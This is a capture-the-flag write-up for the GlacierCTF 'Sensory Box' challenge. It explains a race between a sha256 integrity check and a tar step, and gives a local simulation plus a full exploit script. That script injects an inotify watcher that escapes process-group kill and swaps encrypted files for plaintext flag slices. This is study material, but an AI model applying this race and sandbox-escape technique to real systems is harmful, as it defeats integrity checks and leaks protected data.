# [Sensory Box](https://play.glacierctf.com/challenges#Sensory%20Box-15)

Oh, a carneval is making a stop near you with amazing rides!
Lurking in a dark corner though there is this weird guy with a gigantic collection of dice and a few sensory boxes. The prize for guessing all dice correct should be of unimaginable worth, he claims, and offers you a chance. Can you guess all the dice correctly to get the full prize?

### 1. Read the source

Extract the challenge archive and inspect `sensory_box.py`. The relevant mechanics:

- The flag is split into 6 chunks (`DICE_COMPLEXITY` has 6 entries).
- Each chunk is encrypted with `age` to a freshly generated keypair. The plaintext chunk is written to `/tmp/prize_slices/prize_NN.txt` and never deleted.
- Each box `/boxes/box_NN/` gets `dice.txt` (containing `I am a N-sided dice!`) and `prize.age` (the encrypted slice).
- For each box you get a 3-second blind shell in `/boxes/box_NN/` (stdout and stderr to `/dev/null`), then one guess.
- A correct guess prints the age private key for that box.
- After all rounds: `boxes_content_post = get_boxes_content()` where `get_boxes_content()` runs `find /boxes -type f | sort | xargs sha256sum`. If it differs from the snapshot taken at startup, you get "thief" and exit.
- Otherwise the script prints a base64 `tar cJ` of all `dice.txt` and `prize.age` files. This bundle is printed regardless of whether your guesses were correct.

### 2. Realize fd 0 exfil is dead

The natural idea is that the sensing shell inherits stdin from the parent (only stdout and stderr are redirected to `/dev/null`). Under nsjail `--mode l`, if the parent's stdin were the TCP socket, you could write to fd 0 and leak `dice.txt` back to yourself.

Test that quickly with a one-off debug script that, after the PoW, sends `echo MARK_A >&0` and `python3 -c "import os; os.write(0, b'MARK_B\n')"` during the first sense window. Neither marker comes back. Conclusion: the PoW wrapper pipes I/O between the socket and `sensory_box.py`, so the sensing shell's fd 0 is a pipe read-end and is not writable. You also have no network namespace and no `/proc` (nsjail uses `--disable_proc`). Direct exfil from the blind shell is not possible.

### 3. Find the real channel

You do not actually need the dice values. The end-of-game tarball always contains `prize.age`, and the plaintext slices for those encrypted blobs are sitting in `/tmp/prize_slices/prize_NN.txt`, readable by your uid 1337. The only obstacle is the integrity check. The check reads every file under `/boxes` sequentially via `find | sort | xargs sha256sum`; `tar cJ` runs a few milliseconds later, reading the same files in the same order.

The race window is between the check finishing and tar starting. That window is too small to spin on a timer, but `inotify` gives you a precise edge: `IN_CLOSE_NOWRITE` on `/boxes/box_06/prize.age` fires the instant the check closes that file, and because it is the last file in sorted order, every other file has already been hashed at that point. The check's output is already fixed, so swapping file contents from that moment on cannot change the comparison result. Tar then reads whatever you swapped in.

### 4. Make the watcher survive

The sensing shell is killed at sense end with `os.killpg(proc.pid, SIGKILL)`. `process_group=0` in the Popen puts the shell in its own process group; any child that calls `setpgid(0, 0)` becomes the leader of yet another group and is not reachable by that killpg. So a backgrounded `python3` that setpgids itself survives into the endgame.

The watcher also needs to `os.close(0)` so it does not compete with the parent's `input()` for the guess bytes you send over the socket.

### 5. Make the reaction fast

Open `O_WRONLY` fds on all six `prize.age` files and preload the six slice bytes before arming the inotify watch. When the event fires, the reaction is just six `ftruncate` + `write` calls, about 100 microseconds. That comfortably beats the several-millisecond gap between the check pipeline returning and tar opening its first file. Local simulation with coreutils gave 40/40 successful races, so timing is not fragile.

### 6. Verify locally before touching the remote

Save this as `race_sim.py` and run `python3 race_sim.py 40`:

```python
import io, os, shutil, signal, struct, subprocess, sys, tarfile, tempfile, time, ctypes

BASE = tempfile.mkdtemp(prefix="simbox_")
BOXES = os.path.join(BASE, "boxes")
SLICES = os.path.join(BASE, "tmp", "prize_slices")
FLAG = "gctf{f4k3_l0c4l_t3st_fl4g_v4lue_x93}"

def setup():
    os.makedirs(SLICES)
    chunk_size = -(-len(FLAG) // 6)
    chunks = [FLAG[i:i+chunk_size] for i in range(0, len(FLAG), chunk_size)]
    for i, ch in enumerate(chunks):
        bdir = os.path.join(BOXES, f"box_{i+1:02}")
        os.makedirs(bdir)
        with open(os.path.join(SLICES, f"prize_{i+1:02}.txt"), "w") as f: f.write(ch)
        with open(os.path.join(bdir, "prize.age"), "wb") as f: f.write(b"age-encryption.org/v1\n" + os.urandom(300))
        with open(os.path.join(bdir, "dice.txt"), "w") as f: f.write(f"I am a {123+i}-sided dice!\n")
    return chunks

def get_boxes_content():
    return subprocess.check_output("find %s -type f | sort | xargs sha256sum" % BOXES, shell=True)

WATCHER = r'''
import os, sys, struct, ctypes
try: os.setpgid(0,0)
except OSError: pass
try: os.close(0)
except OSError: pass
L=ctypes.CDLL(None)
s=[open(os.path.join(sys.argv[1],"prize_%02d.txt"%n),"rb").read() for n in range(1,7)]
w=[os.open(os.path.join(sys.argv[2],"box_%02d"%n,"prize.age"),os.O_WRONLY) for n in range(1,7)]
f=L.inotify_init()
L.inotify_add_watch(f,(os.path.join(sys.argv[2],"box_06","prize.age")).encode(),16)
while True:
    b=os.read(f,64)
    if struct.unpack_from("I",b,4)[0]&16: break
for i in range(6):
    os.ftruncate(w[i],0); os.write(w[i],s[i])
os._exit(0)
'''

def run_round(spawn=True):
    setup()
    snap = get_boxes_content()
    w = None
    if spawn:
        w = subprocess.Popen([sys.executable,"-c",WATCHER,SLICES,BOXES],
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                             start_new_session=True)
    time.sleep(0.3)
    post = get_boxes_content()
    ok = (snap == post)
    files = []
    for i in range(6):
        files.append(os.path.join(BOXES, f"box_{i+1:02}", "dice.txt"))
        files.append(os.path.join(BOXES, f"box_{i+1:02}", "prize.age"))
    tb = subprocess.check_output(["tar","cJ"]+files, stderr=subprocess.DEVNULL)
    if w: w.send_signal(signal.SIGKILL)
    tf = tarfile.open(fileobj=io.BytesIO(tb), mode="r:xz")
    leaked = {}
    for m in tf.getmembers():
        if m.name.endswith("prize.age"):
            leaked[m.name] = tf.extractfile(m).read().decode(errors="replace")
    got = "".join(leaked[k] for k in sorted(leaked))
    shutil.rmtree(BOXES, ignore_errors=True)
    shutil.rmtree(os.path.dirname(SLICES), ignore_errors=True)
    return ok and got == FLAG

wins = sum(run_round(True) for _ in range(40))
print("wins:", wins, "/ 40")
```

Expected output: `wins: 40 / 40`. The negative control (pass `False` to `run_round`) leaks nothing.

### 7. Run the actual exploit

Save this as `exploit.py`. It needs `age` and `gmpy2` only for convenience; the only hard requirement is `python3` and `curl` for the PoW solver.

```python
#!/usr/bin/env python3
import base64, io, os, re, socket, subprocess, sys, tarfile, time

HOST = "challs.glacierctf.com"
PORT = 13377
POW_URL = "https://goo.gle/kctf-pow"
DL = os.path.expanduser("~/ctf_sensory_out")
os.makedirs(DL, exist_ok=True)
POW_SOLVER = os.path.join(DL, "kctf_pow.py")

WATCHER = (
    "python3 -c 'import os,struct,ctypes\n"
    "try:\n os.setpgid(0,0)\nexcept OSError:\n pass\n"
    "try:\n os.close(0)\nexcept OSError:\n pass\n"
    "L=ctypes.CDLL(None)\n"
    "s=[open(\"/tmp/prize_slices/prize_%02d.txt\"%n,\"rb\").read() for n in range(1,7)]\n"
    "w=[os.open(\"/boxes/box_%02d/prize.age\"%n,os.O_WRONLY) for n in range(1,7)]\n"
    "f=L.inotify_init()\n"
    "L.inotify_add_watch(f,b\"/boxes/box_06/prize.age\",16)\n"
    "while 1:\n"
    " b=os.read(f,64)\n"
    " if struct.unpack_from(\"I\",b,4)[0]&16:\n"
    "  break\n"
    "for i in range(6):\n"
    " os.ftruncate(w[i],0)\n"
    " os.write(w[i],s[i])\n"
    "os._exit(0)' >/dev/null 2>&1 &"
)

def recv_until(sock, marker, timeout=180):
    data = b""
    sock.settimeout(timeout)
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise EOFError("EOF, tail: %r" % data[-500:])
        data += chunk
    return data

def recv_to_eof(sock, timeout=25.0):
    sock.settimeout(timeout)
    buf = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk: break
            buf += chunk
    except socket.timeout:
        pass
    return buf

def get_pow_solver():
    if not os.path.exists(POW_SOLVER):
        with open(POW_SOLVER, "wb") as f:
            f.write(subprocess.check_output(["curl","-sSL",POW_URL]))
    return POW_SOLVER

def solve_pow(sock):
    banner = recv_until(sock, b"Solution?")
    m = re.search(rb"solve (s\.\S+)", banner)
    out = subprocess.run(["python3", POW_SOLVER, "solve", m.group(1).decode()],
                         capture_output=True, text=True, timeout=600)
    sock.send(out.stdout.strip().encode() + b"\n")

def attempt():
    s = socket.socket(); s.settimeout(180); s.connect((HOST, PORT))
    solve_pow(s)
    for i in range(6):
        recv_until(s, b"GO!", timeout=90)
        time.sleep(0.25)
        s.send(WATCHER.encode() + b"\n")
        recv_until(s, b"What is your guess?", timeout=15)
        s.send(b"1\n")
    tail = recv_to_eof(s, 25); s.close()
    if b"thief" in tail:
        return {}
    b64 = None
    for line in tail.split(b"\n"):
        ls = line.strip()
        if len(ls) > 400 and re.fullmatch(rb"[A-Za-z0-9+/=]+", ls):
            b64 = ls; break
    if not b64: return {}
    tb = base64.b64decode(b64)
    tf = tarfile.open(fileobj=io.BytesIO(tb), mode="r:xz")
    chunks = {}
    for mem in tf.getmembers():
        mm = re.search(rb"box_(\d+)/prize\.age$", mem.name.encode())
        if mm:
            chunks[int(mm.group(1))] = tf.extractfile(mem).read()
    return chunks

def main():
    get_pow_solver()
    collected = {}
    for n in range(1, 6):
        print("attempt", n)
        try:
            chunks = attempt()
        except Exception as e:
            print("failed:", e); continue
        for box, data in sorted(chunks.items()):
            enc = data.startswith(b"age-encryption.org")
            print("  box_%02d: %s" % (box, "ENCRYPTED" if enc else repr(data)))
            if not enc:
                collected[box] = data
        if len(collected) == 6:
            flag = b"".join(collected[k] for k in sorted(collected)).decode(errors="replace")
            print("FLAG:", flag)
            with open(os.path.join(DL,"flag.txt"),"w") as f: f.write(flag)
            return
        print("progress:", sorted(collected), "/ 6")

if __name__ == "__main__":
    main()
```

Run:

```bash
python3 exploit.py
```
